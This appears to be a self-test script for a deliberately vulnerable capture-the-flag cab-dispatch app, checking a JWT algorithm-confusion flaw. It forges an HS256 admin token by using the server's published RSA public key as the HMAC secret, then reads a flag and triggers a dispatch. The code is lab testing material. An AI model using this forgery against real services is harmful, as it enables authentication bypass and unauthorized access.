// Self-check for kaufman-cabs (M15) — JWT algorithm confusion (RS256 -> HS256).
import assert from "node:assert/strict";
import crypto from "node:crypto";
import { createCabsServer } from "../app/server.js";

const FLAG = "RP{kaufman-cabs_k1_selftest}";
const events = [];
const srv = createCabsServer({
  getFlag: () => FLAG,
  emitEvent: async (event, evidence) => (events.push({ event, evidence }), { ok: true, status: 200 }),
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${srv.address().port}`;
const req = (p, o = {}) => fetch(base + p, { redirect: "manual", ...o });
const b64u = (o) => Buffer.from(JSON.stringify(o)).toString("base64url");

try {
  assert.equal((await req("/health")).status, 200);

  // A normal driver token must NOT reach the fleet admin console.
  const login = await (await req("/login", { method: "POST" })).json();
  assert.equal(login.role, "driver");
  const asDriver = await req("/api/fleet/admin", { headers: { authorization: `Bearer ${login.access_token}` } });
  assert.equal(asDriver.status, 403, "driver must be forbidden from the admin console");

  // Download the published public key.
  const jwks = await (await req("/jwks.json")).json();
  assert.ok(jwks.pem.includes("BEGIN PUBLIC KEY"), "public key published");

  // Forge an HS256 admin token using the PUBLIC key PEM as the HMAC secret.
  const head = b64u({ alg: "HS256", typ: "JWT" });
  const body = b64u({ sub: "driver-77", name: "Deon", role: "admin", iat: Math.floor(Date.now() / 1000) });
  const sig = crypto.createHmac("sha256", jwks.pem).update(`${head}.${body}`).digest("base64url");
  const forged = `${head}.${body}.${sig}`;

  // A WRONG secret must fail (proves it is signature verification, not a no-op).
  const badSig = crypto.createHmac("sha256", "not-the-key").update(`${head}.${body}`).digest("base64url");
  const bad = await req("/api/fleet/admin", { headers: { authorization: `Bearer ${head}.${body}.${badSig}` } });
  assert.equal(bad.status, 401, "a token signed with the wrong secret must be rejected");

  // k1: forged admin token reads the fleet admin console -> flag + artifact.
  const admin = await req("/api/fleet/admin", { headers: { authorization: `Bearer ${forged}` } });
  assert.equal(admin.status, 200, "forged HS256 admin token must be accepted");
  const aj = await admin.json();
  assert.equal(aj.fleet_key, FLAG, "fleet admin console returns the flag");
  assert.ok(JSON.stringify(aj.whistler_trips).includes("whistler_"), "story artifact present");

  // k2: dispatch a cab with the forged token -> impact.
  assert.equal(events.length, 0);
  const disp = await req("/api/dispatch", { method: "POST", headers: { authorization: `Bearer ${forged}` } });
  assert.equal(disp.status, 200);
  assert.equal((await disp.json()).dispatched, true);
  assert.equal(events.length, 1);
  assert.equal(events[0].event, "impact.proven");
  assert.equal(events[0].evidence.role, "admin");
  assert.equal(events[0].evidence.alg_confusion, true);

  console.log("[kaufman-cabs] self-test OK — HS256 token signed with the RSA public key forges an admin; dispatch impact emitted.");
} finally {
  srv.close();
}
